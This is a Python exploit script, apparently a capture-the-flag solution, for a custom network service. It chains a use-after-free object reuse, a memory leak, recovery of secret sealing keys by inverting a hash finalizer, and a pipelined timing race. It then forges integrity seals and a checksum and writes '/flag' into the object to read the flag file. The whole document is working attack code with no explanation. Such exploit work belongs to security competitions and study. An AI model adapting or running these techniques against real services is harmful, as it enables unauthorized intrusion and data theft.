#!/usr/bin/env python3
import socket,sys,re,struct
MASK=(1<<64)-1
C1=0xff51afd7ed558ccd
C2=0xc4ceb9fe1a85ec53
K=0x803196d6a2a4c21c

def fmix(x):
    x &= MASK; x ^= x>>33; x=(x*C1)&MASK; x^=x>>33; x=(x*C2)&MASK; x^=x>>33
    return x

def inv_fmix(x):
    x &= MASK
    x ^= x>>33
    x=(x*pow(C2,-1,1<<64))&MASK
    x ^= x>>33
    x=(x*pow(C1,-1,1<<64))&MASK
    x ^= x>>33
    return x

def u16(b,o):return struct.unpack_from('<H',b,o)[0]
def u32(b,o):return struct.unpack_from('<I',b,o)[0]
def u64(b,o):return struct.unpack_from('<Q',b,o)[0]
def p32(b,o,x):struct.pack_into('<I',b,o,x)
def p64(b,o,x):struct.pack_into('<Q',b,o,x)

def seal_a(key,b):
    first=((u16(b,8)<<48)^u64(b,0x24))&MASK
    x=(u64(b,0x10)^key^fmix(first)^(u32(b,0xc)<<17)^((u32(b,0)<<32)|u32(b,4))^K)&MASK
    return fmix(x)
def recover_a(out,b):
    first=((u16(b,8)<<48)^u64(b,0x24))&MASK
    return (inv_fmix(out)^u64(b,0x10)^fmix(first)^(u32(b,0xc)<<17)^((u32(b,0)<<32)|u32(b,4))^K)&MASK

def seal_b(key,b):
    x=((u16(b,0xa)<<48)|u16(b,8))
    x ^= key ^ u64(b,0x10) ^ u64(b,0x18) ^ ((u32(b,4)<<19)&MASK) ^ K
    return fmix(x)
def recover_b(out,b):
    return (inv_fmix(out)^((u16(b,0xa)<<48)|u16(b,8))^u64(b,0x10)^u64(b,0x18)^((u32(b,4)<<19)&MASK)^K)&MASK

def checksum(b):
    t=bytearray(b[:0x9c]);p32(t,0x20,0)
    x=0xca81e7e2
    for v in t:x=((x^v)*0x1000193)&0xffffffff
    return x

def exploit(host,port):
    s=socket.create_connection((host,port),5); f=s.makefile('rwb',buffering=0)
    def recv():
        x=f.readline()
        if not x:raise EOFError('server closed')
        print('<',x.decode().rstrip())
        return x
    def cmd(c,quiet=False):
        if not quiet:print('>',c)
        f.write(c.encode()+b'\n'); x=f.readline()
        if not x:raise EOFError('server closed')
        if not quiet:print('<',x.decode().rstrip())
        return x
    recv()
    x=cmd('NOTE 00')
    obj=int(re.search(rb'OK note=(\d+)',x).group(1))
    assert b'OK bookmark=0' in cmd(f'BOOKMARK {obj}')
    assert f'OK dropped={obj}'.encode() in cmd(f'DROP {obj}')
    for i in range(127):
        x=cmd('NEW',True)
        if f'OK frame={obj}'.encode() not in x:raise RuntimeError((i,x))
        x=cmd(f'DROP {obj}',True)
        if f'OK dropped={obj}'.encode() not in x:raise RuntimeError((i,x))
        if i%16==15:print(f'wrapped {i+1}/127 cycles')
    assert f'OK frame={obj}'.encode() in cmd('NEW')
    x=cmd('READ 0 0 192')
    h=re.search(rb'OK read=([0-9a-f]+)',x).group(1)
    b=bytearray.fromhex(h.decode()); assert len(b)==192
    print('initial:',b.hex())
    print('checksum stored/calc',hex(u32(b,0x20)),hex(checksum(b)))
    ka=recover_a(u64(b,0x18),b); kb=recover_b(u64(b,0x94),b)
    print('recovered keys',hex(ka),hex(kb))
    assert seal_a(ka,b)==u64(b,0x18)
    assert seal_b(kb,b)==u64(b,0x94)
    assert checksum(b)==u32(b,0x20)
    # Arm the timer and start RUN without a network RTT between the commands.
    bytecode=bytes([0x92,obj,0x6f]).hex()
    print(f'> TIMER 100 + RUN {obj} {bytecode} (pipelined)')
    f.write(f'TIMER 100\nRUN {obj} {bytecode}\n'.encode())
    r1=recv();r2=recv()
    if b'checkpoint=1' not in r2:raise RuntimeError('missed checkpoint: '+repr(r2))
    p32(b,4,0x5352858a)
    b[0x24:0x24+8]=b'/flag\0\0\0'
    p64(b,0x18,seal_a(ka,b))
    p64(b,0x94,seal_b(kb,b))
    p32(b,0x20,checksum(b))
    print('forged seals',hex(u64(b,0x18)),hex(u64(b,0x94)),hex(u32(b,0x20)))
    assert b'OK wrote=192' in cmd('WRITE 0 0 '+b.hex())
    out=cmd('RESTORE')
    return out
if __name__=='__main__':
    host=sys.argv[1] if len(sys.argv)>1 else '127.0.0.1';port=int(sys.argv[2]) if len(sys.argv)>2 else 31337
    exploit(host,port)
